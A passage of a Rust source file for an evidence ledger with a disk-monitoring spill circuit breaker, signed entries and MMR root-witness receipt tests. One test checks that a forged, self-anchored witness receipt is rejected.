    /// Return counters for the shared ledger state.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger, test_entry};
    ///
    /// let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// let metrics = ledger.metrics();
    /// assert_eq!(metrics.retained_entries, 1);
    /// ```
    pub fn metrics(&self) -> LedgerMetrics {
        if self.is_poisoned() {
            return self.fail_closed_metrics();
        }
        match self.inner.read() {
            Ok(ledger) => ledger.metrics(),
            Err(_) => {
                self.mark_poisoned();
                self.fail_closed_metrics()
            }
        }
    }

    fn is_poisoned(&self) -> bool {
        self.poisoned.load(Ordering::Acquire)
    }

    fn mark_poisoned(&self) {
        if !self.poisoned.swap(true, Ordering::Release) {
            emit_ledger_lock_poison_fail_closed_event();
        }
    }

    fn fail_closed_snapshot(&self) -> LedgerSnapshot {
        LedgerSnapshot {
            entries: Vec::new(),
            total_appended: 0,
            total_evicted: 0,
            current_bytes: 0,
            capacity: self.capacity.clone(),
        }
    }

    fn fail_closed_metrics(&self) -> LedgerMetrics {
        LedgerMetrics {
            retained_entries: 0,
            total_appended: 0,
            total_evicted: 0,
            current_bytes: 0,
            max_entries: self.capacity.max_entries,
            max_bytes: self.capacity.max_bytes,
        }
    }
}

// Compile-time Send + Sync assertion
const _: () = {
    #[allow(dead_code)]
    fn assert_send_sync<T: Send + Sync>() {}
    #[allow(dead_code)]
    fn check() {
        assert_send_sync::<SharedEvidenceLedger>();
    }
};

// ── LabSpillMode ────────────────────────────────────────────────────

/// Lab/test mode wrapper that spills every entry to a JSONL file.
/// Includes a manual emergency circuit breaker and a disk-monitoring hook for
/// spill protection.
pub struct LabSpillMode {
    ledger: EvidenceLedger,
    spill_writer: SpillWriter,
    /// Circuit breaker configuration
    circuit_breaker: CircuitBreakerState,
}

/// Circuit breaker state for spill protection.
#[derive(Debug, Clone)]
struct CircuitBreakerState {
    /// When true, spill writes are disabled (memory-only mode)
    is_open: bool,
    /// Disk usage threshold (0.0-1.0) when a filesystem usage provider is available
    disk_threshold: f64,
    /// Manual emergency halt flag (admin override)
    emergency_halt: bool,
    /// Path for disk space monitoring (None for generic writers)
    monitor_path: Option<std::path::PathBuf>,
}

/// Circuit breaker status for monitoring/admin interface
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CircuitBreakerStatus {
    /// Whether the circuit breaker is currently open (spill writes disabled)
    pub is_open: bool,
    /// Whether emergency halt is active
    pub emergency_halt: bool,
    /// Current disk usage threshold (0.0-1.0)
    pub disk_threshold: f64,
    /// Current disk usage if available from the monitoring hook (0.0-1.0)
    pub disk_usage: Option<f64>,
    /// Path being monitored for disk space
    pub monitor_path: Option<std::path::PathBuf>,
}

impl CircuitBreakerState {
    /// Create default circuit breaker state for generic writers (no disk monitoring hook)
    fn new_generic() -> Self {
        Self {
            is_open: false,
            disk_threshold: 0.95, // 95% disk usage triggers circuit breaker
            emergency_halt: false,
            monitor_path: None,
        }
    }

    /// Create circuit breaker state for file writers with a disk-monitoring hook
    fn new_with_path(path: &Path) -> Self {
        Self {
            is_open: false,
            disk_threshold: 0.95, // 95% disk usage triggers circuit breaker
            emergency_halt: false,
            monitor_path: Some(path.parent().unwrap_or(path).to_path_buf()),
        }
    }

    /// Check if the circuit breaker should open due to emergency halt or available disk monitoring
    fn should_open(&self) -> Result<bool, String> {
        // Manual emergency halt overrides everything
        if self.emergency_halt {
            return Ok(true);
        }

        // No disk monitoring for generic writers
        let Some(ref monitor_path) = self.monitor_path else {
            return Ok(false);
        };

        // Check disk usage
        match get_disk_usage(monitor_path) {
            Ok(usage) if usage >= self.disk_threshold => Ok(true),
            Ok(_) => Ok(false),
            Err(e) => {
                // On monitoring error, stay conservative but don't fail
                emit_disk_monitoring_error(monitor_path, e.as_str());
                Ok(false)
            }
        }
    }
}

/// Best-effort disk usage hook for the filesystem containing the given path.
fn get_disk_usage(path: &Path) -> Result<f64, String> {
    let total = fs2::total_space(path)
        .map_err(|error| format!("failed to read total space for {}: {error}", path.display()))?;
    if total == 0 {
        return Err(format!(
            "filesystem containing {} reported zero total space",
            path.display()
        ));
    }

    let available = fs2::available_space(path).map_err(|error| {
        format!(
            "failed to read available space for {}: {error}",
            path.display()
        )
    })?;
    let used = total.saturating_sub(available.min(total));
    Ok(used as f64 / total as f64)
}

enum SpillWriter {
    Generic(Box<dyn Write + Send>),
    File(BufWriter<std::fs::File>),
}

fn new_spill_file_writer(file: std::fs::File) -> BufWriter<std::fs::File> {
    BufWriter::with_capacity(SPILL_FILE_BUFFER_BYTES, file)
}

impl SpillWriter {
    fn append_json_entry<T>(&mut self, value: &T) -> Result<usize, LedgerError>
    where
        T: Serialize,
    {
        match self {
            Self::Generic(writer) => {
                let mut counting = CountingWrite::new(writer.as_mut());
                serde_json::to_writer(&mut counting, value).map_err(|e| {
                    LedgerError::SpillError {
                        reason: format!("JSON error: {e}"),
                    }
                })?;
                let json_bytes = counting.bytes_written();
                counting
                    .write_all(b"\n")
                    .map_err(|e| LedgerError::SpillError {
                        reason: format!("write: {e}"),
                    })?;
                Ok(json_bytes)
                // NOTE: Generic spill intentionally leaves buffering policy to the caller's
                // writer. Use sync_durability() or drop/close the writer to flush buffered bytes.
            }
            Self::File(file) => {
                let mut counting = CountingWrite::new(file);
                serde_json::to_writer(&mut counting, value).map_err(|e| {
                    LedgerError::SpillError {
                        reason: format!("JSON error: {e}"),
                    }
                })?;
                let json_bytes = counting.bytes_written();
                counting
                    .write_all(b"\n")
                    .map_err(|e| LedgerError::SpillError {
                        reason: format!("write: {e}"),
                    })?;
                Ok(json_bytes)
                // NOTE: File-backed spill intentionally leaves data buffered between appends.
                // Use sync_durability() or drop/close the writer to flush buffered bytes.
            }
        }
    }

    /// Sync accumulated writes to durable storage for critical evidence preservation.
    fn sync_durability(&mut self) -> Result<(), LedgerError> {
        match self {
            Self::Generic(writer) => writer.flush().map_err(|e| LedgerError::SpillError {
                reason: format!("flush: {e}"),
            }),
            Self::File(file) => {
                file.flush().map_err(|e| LedgerError::SpillError {
                    reason: format!("flush: {e}"),
                })?;
                file.get_ref()
                    .sync_all()
                    .map_err(|e| LedgerError::SpillError {
                        reason: format!("sync: {e}"),
                    })
            }
        }
    }
}

impl LabSpillMode {
    /// Create a lab-mode ledger that spills to the given writer.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity};
    ///
    /// let spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// assert!(spill.is_empty());
    /// ```
    pub fn new(capacity: LedgerCapacity, writer: Box<dyn Write + Send>) -> Self {
        Self {
            ledger: EvidenceLedger::new(capacity),
            spill_writer: SpillWriter::Generic(writer),
            circuit_breaker: CircuitBreakerState::new_generic(),
        }
    }

    /// Create a lab-mode ledger with signature verification enabled.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use ed25519_dalek::SigningKey;
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity};
    ///
    /// let signing_key = SigningKey::from_bytes(&[7_u8; 32]);
    /// let spill = LabSpillMode::with_verifying_key(
    ///     LedgerCapacity::new(4, 4096),
    ///     signing_key.verifying_key(),
    ///     Box::new(Vec::<u8>::new()),
    /// );
    /// assert!(spill.is_empty());
    /// ```
    pub fn with_verifying_key(
        capacity: LedgerCapacity,
        verifying_key: VerifyingKey,
        writer: Box<dyn Write + Send>,
    ) -> Self {
        Self {
            ledger: EvidenceLedger::with_verifying_key(capacity, verifying_key),
            spill_writer: SpillWriter::Generic(writer),
            circuit_breaker: CircuitBreakerState::new_generic(),
        }
    }

    /// Create a lab-mode ledger that spills to a file path.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity};
    ///
    /// let dir = tempfile::tempdir().unwrap();
    /// let spill = LabSpillMode::with_file(LedgerCapacity::new(4, 4096), &dir.path().join("spill.jsonl")).unwrap();
    /// assert!(spill.is_empty());
    /// ```
    pub fn with_file(
        capacity: LedgerCapacity,
        path: &std::path::Path,
    ) -> Result<Self, LedgerError> {
        let file = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(path)
            .map_err(|e| LedgerError::SpillError {
                reason: format!("failed to open: {e}"),
            })?;
        Ok(Self {
            ledger: EvidenceLedger::new(capacity),
            spill_writer: SpillWriter::File(new_spill_file_writer(file)),
            circuit_breaker: CircuitBreakerState::new_with_path(path),
        })
    }

    /// Create a lab-mode ledger with signature verification enabled that spills to a file path.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use ed25519_dalek::SigningKey;
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity};
    ///
    /// let signing_key = SigningKey::from_bytes(&[7_u8; 32]);
    /// let dir = tempfile::tempdir().unwrap();
    /// let spill = LabSpillMode::with_file_and_verifying_key(
    ///     LedgerCapacity::new(4, 4096),
    ///     signing_key.verifying_key(),
    ///     &dir.path().join("spill.jsonl"),
    /// ).unwrap();
    /// assert!(spill.is_empty());
    /// ```
    pub fn with_file_and_verifying_key(
        capacity: LedgerCapacity,
        verifying_key: VerifyingKey,
        path: &std::path::Path,
    ) -> Result<Self, LedgerError> {
        let file = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(path)
            .map_err(|e| LedgerError::SpillError {
                reason: format!("failed to open: {e}"),
            })?;
        Ok(Self {
            ledger: EvidenceLedger::with_verifying_key(capacity, verifying_key),
            spill_writer: SpillWriter::File(new_spill_file_writer(file)),
            circuit_breaker: CircuitBreakerState::new_with_path(path),
        })
    }

    /// Append an entry, also writing it to the spill file.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity, test_entry};
    ///
    /// let mut spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// spill.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(spill.len(), 1);
    /// ```
    pub fn append(&mut self, entry: EvidenceEntry) -> Result<EntryId, LedgerError> {
        let (entry, entry_size, entry_hash, replay_signature) =
            self.ledger.validate_append(entry)?;
        // CIRCUIT BREAKER: Check manual halt state and any available disk monitoring
        let should_open = self.circuit_breaker.should_open().unwrap_or(false);
        let was_open = self.circuit_breaker.is_open;

        if should_open && !was_open {
            // Circuit breaker opening - log event and switch to memory-only mode
            self.circuit_breaker.is_open = true;
            emit_ledger_circuit_breaker_opened();
        } else if !should_open && was_open {
            // Circuit breaker closing - resume spill writes
            self.circuit_breaker.is_open = false;
            emit_ledger_circuit_breaker_closed();
        }

        // Only attempt spill write if circuit breaker is closed
        if !self.circuit_breaker.is_open {
            let json_bytes = self.spill_writer.append_json_entry(&entry)?;
            let id =
                self.ledger
                    .append_prevalidated(entry, entry_size, entry_hash, replay_signature);
            emit_ledger_spill_event(id, json_bytes);
            Ok(id)
        } else {
            // Circuit breaker open - memory-only mode
            let id =
                self.ledger
                    .append_prevalidated(entry, entry_size, entry_hash, replay_signature);
            emit_ledger_spill_skipped(id);
            Ok(id)
        }
    }

    /// Emergency admin command: halt all evidence ledger spill writes
    ///
    /// Use during incidents to prevent disk exhaustion. Evidence continues
    /// to be stored in memory but will not be written to disk until resumed.
    pub fn emergency_halt(&mut self) {
        if !self.circuit_breaker.emergency_halt {
            self.circuit_breaker.emergency_halt = true;
            self.circuit_breaker.is_open = true;
            emit_ledger_emergency_halt_activated();
        }
    }

    /// Admin command: resume evidence ledger spill writes after emergency halt
    pub fn emergency_resume(&mut self) {
        if self.circuit_breaker.emergency_halt {
            self.circuit_breaker.emergency_halt = false;
            // Note: circuit breaker state will be re-evaluated on next append()
            emit_ledger_emergency_halt_cleared();
        }
    }

    /// Get circuit breaker status for monitoring/debugging
    pub fn circuit_breaker_status(&self) -> CircuitBreakerStatus {
        let disk_usage = if let Some(ref path) = self.circuit_breaker.monitor_path {
            get_disk_usage(path).ok()
        } else {
            None
        };

        CircuitBreakerStatus {
            is_open: self.circuit_breaker.is_open,
            emergency_halt: self.circuit_breaker.emergency_halt,
            disk_threshold: self.circuit_breaker.disk_threshold,
            disk_usage,
            monitor_path: self.circuit_breaker.monitor_path.clone(),
        }
    }

    /// Update disk usage threshold (admin command)
    pub fn set_disk_threshold(&mut self, threshold: f64) -> Result<(), String> {
        if !(0.0..=1.0).contains(&threshold) {
            return Err("threshold must be between 0.0 and 1.0".to_string());
        }
        self.circuit_breaker.disk_threshold = threshold;
        Ok(())
    }

    /// Sync all accumulated evidence entries to durable storage.
    ///
    /// Call this after batches of critical evidence entries to ensure durability.
    /// Individual append() calls are buffered for performance.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity, test_entry};
    ///
    /// let mut spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// spill.append(test_entry("DEC-001", 1)).unwrap();
    /// spill.sync_evidence_durability().unwrap();
    /// ```
    pub fn sync_evidence_durability(&mut self) -> Result<(), LedgerError> {
        self.spill_writer.sync_durability()
    }

    /// Borrow the underlying bounded ledger.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity};
    ///
    /// let spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// assert_eq!(spill.ledger().capacity().max_entries, 4);
    /// ```
    pub fn ledger(&self) -> &EvidenceLedger {
        &self.ledger
    }

    /// Return the number of retained entries in lab mode.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity, test_entry};
    ///
    /// let mut spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// spill.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(spill.len(), 1);
    /// ```
    pub fn len(&self) -> usize {
        self.ledger.len()
    }

    /// Return whether the lab-mode ledger has no retained entries.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity};
    ///
    /// let spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// assert!(spill.is_empty());
    /// ```
    pub fn is_empty(&self) -> bool {
        self.ledger.is_empty()
    }

    /// Snapshot the retained lab-mode ledger entries.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity, test_entry};
    ///
    /// let mut spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// spill.append(test_entry("DEC-001", 1)).unwrap();
    /// let snapshot = spill.snapshot();
    /// assert_eq!(snapshot.entries.len(), 1);
    /// ```
    pub fn snapshot(&self) -> LedgerSnapshot {
        self.ledger.snapshot()
    }

    /// Return counters from the retained lab-mode ledger.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LabSpillMode, LedgerCapacity, test_entry};
    ///
    /// let mut spill = LabSpillMode::new(LedgerCapacity::new(4, 4096), Box::new(Vec::<u8>::new()));
    /// spill.append(test_entry("DEC-001", 1)).unwrap();
    /// let metrics = spill.metrics();
    /// assert_eq!(metrics.retained_entries, 1);
    /// ```
    pub fn metrics(&self) -> LedgerMetrics {
        self.ledger.metrics()
    }
}

// ── Test helper ─────────────────────────────────────────────────────

/// Create a minimal test evidence entry without signature.
/// Use `sign_evidence_entry` to add a signature before appending to ledger.
///
/// # Examples
///
/// ```rust
/// use frankenengine_node::observability::evidence_ledger::test_entry;
///
/// let entry = test_entry("DEC-001", 7);
/// assert_eq!(entry.decision_id, "DEC-001");
/// assert_eq!(entry.epoch_id, 7);
/// ```
pub fn test_entry(decision_id: &str, epoch_id: u64) -> EvidenceEntry {
    EvidenceEntry {
        schema_version: "1.0".to_string(),
        entry_id: None,
        decision_id: decision_id.to_string(),
        decision_kind: DecisionKind::Admit,
        decision_time: "2026-02-20T12:00:00Z".to_string(),
        timestamp_ms: epoch_id.saturating_mul(1000),
        trace_id: format!("trace-{decision_id}"),
        epoch_id,
        payload: serde_json::json!({}),
        size_bytes: 0,
        signature: String::new(),
        prev_entry_hash: String::new(),
    }
}

// ── Tests ───────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;
    use ed25519_dalek::{SigningKey, VerifyingKey};
    use std::io;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::{Arc, Mutex};

    fn measure_elapsed<T>(operation: impl FnOnce() -> T) -> (T, std::time::Duration) {
        let started_at = std::time::Instant::now();
        let output = operation();
        (output, started_at.elapsed())
    }

    struct FailingWriteWriter;

    impl Write for FailingWriteWriter {
        fn write(&mut self, _buf: &[u8]) -> io::Result<usize> {
            Err(io::Error::other("write failed"))
        }

        fn flush(&mut self) -> io::Result<()> {
            Ok(())
        }
    }

    struct FailingFlushWriter;

    impl Write for FailingFlushWriter {
        fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
            Ok(buf.len())
        }

        fn flush(&mut self) -> io::Result<()> {
            Err(io::Error::other("flush failed"))
        }
    }

    struct PanicOnWriteWriter;

    impl Write for PanicOnWriteWriter {
        fn write(&mut self, _buf: &[u8]) -> io::Result<usize> {
            Err(io::Error::other(
                "spill writer should not be called for oversized entry",
            ))
        }

        fn flush(&mut self) -> io::Result<()> {
            Ok(())
        }
    }

    #[derive(Clone)]
    struct SharedBufferWriter {
        buffer: Arc<Mutex<Vec<u8>>>,
    }

    impl SharedBufferWriter {
        fn new() -> (Self, Arc<Mutex<Vec<u8>>>) {
            let buffer = Arc::new(Mutex::new(Vec::new()));
            (
                Self {
                    buffer: Arc::clone(&buffer),
                },
                buffer,
            )
        }
    }

    impl Write for SharedBufferWriter {
        fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
            self.buffer
                .lock()
                .map_err(|_| io::Error::other("capture buffer lock poisoned"))?
                .extend_from_slice(buf);
            Ok(buf.len())
        }

        fn flush(&mut self) -> io::Result<()> {
            Ok(())
        }
    }

    #[derive(Clone)]
    struct FlushCountingWriter {
        buffer: Arc<Mutex<Vec<u8>>>,
        flush_count: Arc<AtomicUsize>,
    }

    impl FlushCountingWriter {
        fn new() -> (Self, Arc<Mutex<Vec<u8>>>, Arc<AtomicUsize>) {
            let buffer = Arc::new(Mutex::new(Vec::new()));
            let flush_count = Arc::new(AtomicUsize::new(0));
            (
                Self {
                    buffer: Arc::clone(&buffer),
                    flush_count: Arc::clone(&flush_count),
                },
                buffer,
                flush_count,
            )
        }
    }

    impl Write for FlushCountingWriter {
        fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
            self.buffer
                .lock()
                .map_err(|_| io::Error::other("capture buffer lock poisoned"))?
                .extend_from_slice(buf);
            Ok(buf.len())
        }

        fn flush(&mut self) -> io::Result<()> {
            self.flush_count.fetch_add(1, Ordering::SeqCst);
            Ok(())
        }
    }

    fn make_entry(id: &str, epoch: u64) -> EvidenceEntry {
        let (signing_key, _) = test_keys();
        make_signed_entry(id, epoch, &signing_key)
    }

    // Test helpers for signature verification
    fn test_keys() -> (SigningKey, VerifyingKey) {
        let signing_key = SigningKey::from_bytes(&[42u8; 32]);
        let verifying_key = signing_key.verifying_key();
        (signing_key, verifying_key)
    }

    fn default_verifying_key() -> VerifyingKey {
        let (_, verifying_key) = test_keys();
        verifying_key
    }

    fn make_signed_entry(id: &str, epoch: u64, signing_key: &SigningKey) -> EvidenceEntry {
        let mut entry = test_entry(id, epoch);
        sign_evidence_entry(&mut entry, signing_key);
        entry
    }

    /// The witness group/policy the ledger fixtures speak for.
    const LEDGER_WITNESS_GROUP: &str = "ledger-witnesses";
    const LEDGER_WITNESS_POLICY: &str = "policy-a";

    /// bd-7fubt: the trust anchor a verifier holds out of band. Built from the
    /// same signer set the fixture signs with, so a well-formed receipt verifies
    /// and a receipt carrying its own signer set does not.
    fn make_mmr_root_witness_anchor() -> MmrRootWitnessTrustAnchor {
        MmrRootWitnessTrustAnchor::new(
            LEDGER_WITNESS_GROUP,
            LEDGER_WITNESS_POLICY,
            make_mmr_root_witness_receipt(1_700_000_000).threshold_config,
        )
        .expect("valid witness trust anchor")
    }

    fn make_mmr_root_witness_receipt(observed_at_unix_seconds: u64) -> MmrRootWitnessReceipt {
        use crate::control_plane::mmr_proofs::{
            MMR_ROOT_WITNESS_ARTIFACT_ID, MMR_ROOT_WITNESS_CONNECTOR_ID, MmrRoot, marker_leaf_hash,
            mmr_root_witness_artifact, mmr_root_witness_statement,
        };
        use crate::security::threshold_sig::{SignerKey, ThresholdConfig, sign};

        let signing_keys = [
            SigningKey::from_bytes(&[17_u8; 32]),
            SigningKey::from_bytes(&[23_u8; 32]),
            SigningKey::from_bytes(&[42_u8; 32]),
        ];
        let signer_keys = signing_keys
            .iter()
            .enumerate()
            .map(|(idx, signing_key)| SignerKey {
                key_id: format!("witness-{}", idx + 1),
                public_key_hex: hex::encode(signing_key.verifying_key().to_bytes()),
            })
            .collect::<Vec<_>>();
        let threshold_config = ThresholdConfig {
            threshold: 2,
            total_signers: 3,
            signer_keys,
        };
        let root = MmrRoot {
            tree_size: 7,
            root_hash: marker_leaf_hash("ledger-witness-root"),
        };
        let statement = mmr_root_witness_statement(
            &root,
            observed_at_unix_seconds,
            LEDGER_WITNESS_GROUP,
            LEDGER_WITNESS_POLICY,
        )
        .expect("witness statement");
        let signatures = signing_keys
            .iter()
            .zip(threshold_config.signer_keys.iter())
            .take(2)
            .map(|(signing_key, signer_key)| {
                sign(
                    signing_key,
                    &signer_key.key_id,
                    MMR_ROOT_WITNESS_ARTIFACT_ID,
                    MMR_ROOT_WITNESS_CONNECTOR_ID,
                    &statement.content_hash,
                )
            })
            .collect::<Vec<_>>();
        let witness_artifact =
            mmr_root_witness_artifact(&statement, signatures).expect("witness artifact");

        MmrRootWitnessReceipt {
            statement,
            threshold_config,
            witness_artifact,
            trace_id: "trace-ledger-witness".to_string(),
            timestamp: "2026-02-20T12:00:00Z".to_string(),
        }
    }

    #[test]
    fn mmr_root_witness_receipt_appends_proof_of_anteriority_entry() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 100_000));
        let receipt = make_mmr_root_witness_receipt(1_700_000_000);

        let (entry_id, verification) = ledger
            .append_mmr_root_witness_receipt(
                &receipt,
                &make_mmr_root_witness_anchor(),
                1_700_000_100,
            )
            .expect("root witness receipt should append");

        assert_eq!(entry_id, EntryId(1));
        assert_eq!(verification.valid_signatures, 2);
        assert_eq!(verification.threshold, 2);
        assert_eq!(ledger.total_appended(), 1);

        let snapshot = ledger.snapshot();
        let (_, entry) = &snapshot.entries[0];
        assert_eq!(
            entry.schema_version,
            MMR_ROOT_WITNESS_EVIDENCE_SCHEMA_VERSION
        );
        assert!(
            entry
                .decision_id
                .starts_with(MMR_ROOT_WITNESS_EVIDENCE_DECISION_PREFIX)
        );
        assert_eq!(entry.decision_kind, DecisionKind::Admit);
        assert_eq!(entry.epoch_id, receipt.statement.root.tree_size);
        assert_eq!(entry.timestamp_ms, 1_700_000_000_000);
        assert_eq!(
            entry.payload["schema_version"].as_str(),
            Some(MMR_ROOT_WITNESS_EVIDENCE_SCHEMA_VERSION)
        );
        assert_eq!(
            entry.payload["verification"]["content_hash"].as_str(),
            Some(receipt.statement.content_hash.as_str())
        );
        assert_eq!(
            entry.payload["verification"]["event_codes"]
                .as_array()
                .expect("event codes")
                .last()
                .and_then(serde_json::Value::as_str),
            Some("FN-MMR-ROOT-WITNESS-ANTERIORITY-VERIFIED")
        );
    }

    #[test]
    fn mmr_root_witness_receipt_rejects_postdated_anteriority() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 100_000));
        let receipt = make_mmr_root_witness_receipt(1_700_000_100);

        let result = ledger.append_mmr_root_witness_receipt(
            &receipt,
            &make_mmr_root_witness_anchor(),
            1_700_000_000,
        );

        assert!(
            matches!(result, Err(LedgerError::InvalidEvidence { .. })),
            "expected invalid evidence, got {result:?}"
        );
        assert!(ledger.is_empty());
    }

    #[test]
    fn mmr_root_witness_receipt_rejects_a_self_anchored_forgery() {
        // bd-7fubt: the forgery this anchor exists to stop. An attacker with ONE
        // keypair of their own can mint a statement for any root at any claimed
        // observation time, sign the artifact, and set
        // `threshold_config = 1-of-1 over their own key`. Verification used to
        // read the signer set off the receipt, so this returned Ok and the ledger
        // recorded it as proof the root had been observed by the cutoff.
        use crate::control_plane::mmr_proofs::{
            MMR_ROOT_WITNESS_ARTIFACT_ID, MMR_ROOT_WITNESS_CONNECTOR_ID, MmrRoot, marker_leaf_hash,
            mmr_root_witness_artifact, mmr_root_witness_statement,
        };
        use crate::security::threshold_sig::{SignerKey, ThresholdConfig, sign};

        let attacker = SigningKey::from_bytes(&[99_u8; 32]);
        let attacker_config = ThresholdConfig {
            threshold: 1,
            total_signers: 1,
            signer_keys: vec![SignerKey {
                key_id: "attacker-witness".to_string(),
                public_key_hex: hex::encode(attacker.verifying_key().to_bytes()),
            }],
        };
        let root = MmrRoot {
            tree_size: 1,
            root_hash: marker_leaf_hash("attacker-invented-root"),
        };
        let statement = mmr_root_witness_statement(
            &root,
            1_700_000_000,
            LEDGER_WITNESS_GROUP,
            LEDGER_WITNESS_POLICY,
        )
        .expect("witness statement");
        let signatures = vec![sign(
            &attacker,
            "attacker-witness",
            MMR_ROOT_WITNESS_ARTIFACT_ID,
            MMR_ROOT_WITNESS_CONNECTOR_ID,
            &statement.content_hash,
        )];
        let witness_artifact =
            mmr_root_witness_artifact(&statement, signatures).expect("witness artifact");
        let forged = MmrRootWitnessReceipt {
            statement,
            threshold_config: attacker_config,
            witness_artifact,
            trace_id: "trace-attacker".to_string(),
            timestamp: "2026-02-20T12:00:00Z".to_string(),
        };

        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 100_000));
        let result = ledger.append_mmr_root_witness_receipt(
            &forged,
            &make_mmr_root_witness_anchor(),
            1_700_000_100,
        );

        assert!(
            matches!(result, Err(LedgerError::InvalidEvidence { .. })),
            "a receipt carrying its own signer set must not verify, got {result:?}"
        );
        assert!(ledger.is_empty());
    }

    fn make_entry_with_payload(id: &str, epoch: u64, payload_size: usize) -> EvidenceEntry {
        let padding = "x".repeat(payload_size);
        let (signing_key, _) = test_keys();
        let mut entry = EvidenceEntry {
            schema_version: "1.0".to_string(),
            entry_id: None,
            decision_id: id.to_string(),
            decision_kind: DecisionKind::Deny,
            decision_time: "2026-02-20T12:00:00Z".to_string(),
            timestamp_ms: epoch.saturating_mul(1000),
            trace_id: format!("trace-{id}"),
            epoch_id: epoch,
            payload: serde_json::json!({"padding": padding}),
            size_bytes: 0,
            signature: String::new(),
            prev_entry_hash: String::new(),
        };
        sign_evidence_entry(&mut entry, &signing_key);
        entry
    }

    struct EvidenceLedgerConfig {
        max_entries: usize,
        max_bytes: usize,
        lab_mode: bool,
        enable_spill: bool,
        spill_writer: Option<Box<dyn Write + Send>>,
    }

    impl Default for EvidenceLedgerConfig {
        fn default() -> Self {
            Self {
                max_entries: 100,
                max_bytes: 1_000_000,
                lab_mode: false,
                enable_spill: false,
                spill_writer: None,
            }
        }
    }

    impl From<EvidenceLedgerConfig> for LedgerCapacity {
        fn from(config: EvidenceLedgerConfig) -> Self {
            let _ = (config.lab_mode, config.enable_spill, config.spill_writer);
            Self::new(config.max_entries, config.max_bytes)
        }
    }

    fn run_sequence(
        capacity: LedgerCapacity,
        start: u64,
        end: u64,
        verifying_key: VerifyingKey,
    ) -> EvidenceLedger {
        let (signing_key, _) = test_keys();
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);
        for i in start..=end {
            ledger
                .append(make_signed_entry(&format!("DEC-{i:03}"), i, &signing_key))
                .expect("metamorphic append should succeed");
        }
        ledger
    }

    fn snapshot_decision_ids(snapshot: &LedgerSnapshot) -> Vec<String> {
        snapshot
            .entries
            .iter()
            .map(|(_, entry)| entry.decision_id.clone())
            .collect()
    }

    fn iter_decision_ids(ledger: &EvidenceLedger) -> Vec<String> {
        ledger
            .iter_all()
            .map(|(_, entry, _)| entry.decision_id.clone())
            .collect()
    }

    fn captured_text(buffer: &Arc<Mutex<Vec<u8>>>) -> String {
        String::from_utf8(buffer.lock().expect("capture buffer should lock").clone())
            .expect("captured audit log should be utf8")
    }

    fn parsed_spill_entries(buffer: &Arc<Mutex<Vec<u8>>>) -> Vec<EvidenceEntry> {
        captured_text(buffer)
            .lines()
            .map(|line| serde_json::from_str(line).expect("spill line should parse"))
            .collect()
    }

    // ── Basic operations ──

    #[test]
    fn new_ledger_is_empty() {
        let ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        assert!(ledger.is_empty());
        assert_eq!(ledger.len(), 0);
        assert_eq!(ledger.current_bytes(), 0);
        assert_eq!(ledger.total_appended(), 0);
        assert_eq!(ledger.total_evicted(), 0);
    }

    #[test]
    fn append_single_entry() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        let id = ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        assert_eq!(id, EntryId(1));
        assert_eq!(ledger.len(), 1);
        assert_eq!(ledger.total_appended(), 1);
        assert!(ledger.current_bytes() > 0);
    }

    #[test]
    fn append_multiple_entries() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        for i in 1..=5 {
            let id = ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
